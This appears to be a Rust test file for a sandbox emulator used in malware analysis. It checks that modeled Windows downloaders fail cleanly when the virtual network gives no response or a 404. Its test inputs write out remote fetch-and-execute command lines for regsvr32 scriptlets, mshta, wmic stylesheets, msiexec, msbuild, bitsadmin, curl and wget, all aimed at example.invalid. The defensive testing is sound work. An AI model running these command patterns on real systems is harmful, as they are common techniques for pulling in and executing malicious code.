use super::*;

#[test]
fn powershell_can_use_a_virtual_network_responder() {
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .set_network_responder(|request: &emulator_core::NetworkRequest| {
            assert_eq!(request.method, "POST");
            assert_eq!(request.body, b"hello");
            Ok(Some(emulator_core::NetworkResponse::text("virtual reply")))
        });
    let result = runbox.emulate(RunboxInput::PowerShellScript(
        "$r = Invoke-WebRequest 'https://example.invalid/reply' -Method POST -Body 'hello'; Set-Content C:\\reply.txt $r.Content -NoNewline".into(),
    )).unwrap();
    assert_eq!(
        runbox.host().virtual_file(r"C:\reply.txt"),
        Some(b"virtual reply".as_slice())
    );
    assert_eq!(
        result.snapshot.network_activity[0].outcome,
        emulator_core::NetworkOutcome::Responded
    );
}
#[test]
fn unavailable_network_responses_fail_modeled_downloaders() {
    for max_trace_events in [0, 100] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_trace_events,
            ..AnalysisLimits::default()
        });
        for (program, args) in [
            (
                "curl",
                vec!["-o", r"C:\out.txt", "https://example.invalid/a"],
            ),
            ("wget", vec!["https://example.invalid/b"]),
            ("finger", vec!["test@example.invalid"]),
        ] {
            let result = runbox
                .process_request(ProcessIntent {
                    program: program.into(),
                    args: args.iter().map(|arg| (*arg).into()).collect(),
                    command_line: format!("{program} {}", args.join(" ")),
                    origin: "test".into(),
                    depth: 0,
                    stdin: Vec::new(),
                    current_directory: String::new(),
                    causes: Vec::new(),
                })
                .unwrap()
                .unwrap();
            assert_ne!(result.exit_code, 0, "{program} reported success");
            assert!(!result.stderr.is_empty(), "{program} omitted its error");
        }

        assert!(runbox.host().virtual_file(r"C:\out.txt").is_none());
        let command = "curl https://example.invalid/a && echo should-not-run";
        let result = runbox
            .process_request(ProcessIntent {
                program: "cmd.exe".into(),
                args: vec!["/c".into(), command.into()],
                command_line: format!("cmd.exe /c {command}"),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: String::new(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_ne!(result.exit_code, 0);
        assert!(result.stdout.is_empty());
    }
}

#[test]
fn bitsadmin_reports_failure_when_a_transfer_has_no_response() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "bitsadmin.exe".into(),
            args: vec![
                "/transfer".into(),
                "job".into(),
                "https://example.invalid/file".into(),
                r"C:\file".into(),
            ],
            command_line: r"bitsadmin.exe /transfer job https://example.invalid/file C:\file"
                .into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
    assert!(runbox.host().virtual_file(r"C:\file").is_none());
}
#[test]
fn powershell_child_preserves_error_stream_without_trace() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_trace_events: 0,
        ..AnalysisLimits::default()
    });
    let result = runbox
        .process_request(ProcessIntent {
            program: "powershell.exe".into(),
            args: vec![
                "-Command".into(),
                "Write-Error 'failure'; Write-Output 'after'".into(),
            ],
            command_line: "powershell.exe -Command Write-Error failure".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["after"]);
    assert_eq!(result.stderr_lines(), ["failure"]);
}
#[test]
fn remote_mshta_reports_unavailable_document() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "mshta.exe".into(),
            args: vec!["https://example.invalid/page.hta".into()],
            command_line: "mshta.exe https://example.invalid/page.hta".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
    assert!(runbox.host().snapshot().artifacts.is_empty());
}
#[test]
fn remote_wmic_reports_unavailable_stylesheet_without_claiming_retrieval() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "wmic.exe".into(),
            args: vec![
                "os".into(),
                "get".into(),
                "name".into(),
                "/format:https://example.invalid/a.xsl".into(),
            ],
            command_line: "wmic.exe os get name /format:https://example.invalid/a.xsl".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
    assert!(!runbox
        .host()
        .snapshot()
        .trace
        .iter()
        .any(|event| event.message.contains("was retrieved")));
}
#[test]
fn remote_msiexec_reports_unavailable_package() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "msiexec.exe".into(),
            args: vec!["/i".into(), "https://example.invalid/a.msi".into()],
            command_line: "msiexec.exe /i https://example.invalid/a.msi".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
    assert!(runbox.host().snapshot().artifacts.is_empty());
}
#[test]
fn remote_regsvr32_reports_unavailable_scriptlet() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "regsvr32.exe".into(),
            args: vec![
                "/s".into(),
                "/n".into(),
                "/u".into(),
                "/i:https://example.invalid/a.sct".into(),
                "scrobj.dll".into(),
            ],
            command_line: "regsvr32.exe /s /n /u /i:https://example.invalid/a.sct scrobj.dll"
                .into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
}
#[test]
fn wget_reports_http_error_without_writing_error_page() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/missing",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"not found".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "wget.exe".into(),
            args: vec![
                "https://example.invalid/missing".into(),
                "-O".into(),
                "C:\\Temp\\missing".into(),
            ],
            command_line: "wget.exe https://example.invalid/missing -O C:\\Temp\\missing".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 8);
    assert!(!result.stderr.is_empty());
    assert!(runbox.host().virtual_file(r"C:\Temp\missing").is_none());
}
#[test]
fn remote_msiexec_does_not_install_http_error_page() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/a.msi",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"not found".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "msiexec.exe".into(),
            args: vec!["/i".into(), "https://example.invalid/a.msi".into()],
            command_line: "msiexec.exe /i https://example.invalid/a.msi".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 1619);
    assert!(runbox.host().snapshot().artifacts.is_empty());
}
#[test]
fn remote_msbuild_rejects_http_error_page() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/a.proj",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"<Project><Exec Command=\"echo unexpected\"/></Project>".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "msbuild.exe".into(),
            args: vec!["https://example.invalid/a.proj".into()],
            command_line: "msbuild.exe https://example.invalid/a.proj".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(runbox.host().snapshot().artifacts.is_empty());
}
#[test]
fn bitsadmin_rejects_http_error_page() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/missing",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"not found".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "bitsadmin.exe".into(),
            args: vec![
                "/transfer".into(),
                "job".into(),
                "https://example.invalid/missing".into(),
                "C:\\Temp\\missing".into(),
            ],
            command_line:
                "bitsadmin.exe /transfer job https://example.invalid/missing C:\\Temp\\missing"
                    .into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(result
        .stderr_lines()
        .iter()
        .any(|line| line.contains("404")));
    assert!(runbox.host().virtual_file(r"C:\Temp\missing").is_none());
}
#[test]
fn remote_wmic_rejects_http_error_stylesheet() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/a.xsl",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"not found".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "wmic.exe".into(),
            args: vec![
                "os".into(),
                "get".into(),
                "name".into(),
                "/format:https://example.invalid/a.xsl".into(),
            ],
            command_line: "wmic.exe os get name /format:https://example.invalid/a.xsl".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(runbox.host().snapshot().artifacts.is_empty());
    assert!(!runbox
        .host()
        .snapshot()
        .trace
        .iter()
        .any(|event| event.message.contains("was retrieved")));
}
#[test]
fn remote_regsvr32_rejects_http_error_scriptlet() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/a.sct",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"not found".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "regsvr32.exe".into(),
            args: vec![
                "/s".into(),
                "/n".into(),
                "/u".into(),
                "/i:https://example.invalid/a.sct".into(),
                "scrobj.dll".into(),
            ],
            command_line: "regsvr32.exe /s /n /u /i:https://example.invalid/a.sct scrobj.dll"
                .into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(runbox.host().snapshot().artifacts.is_empty());
}
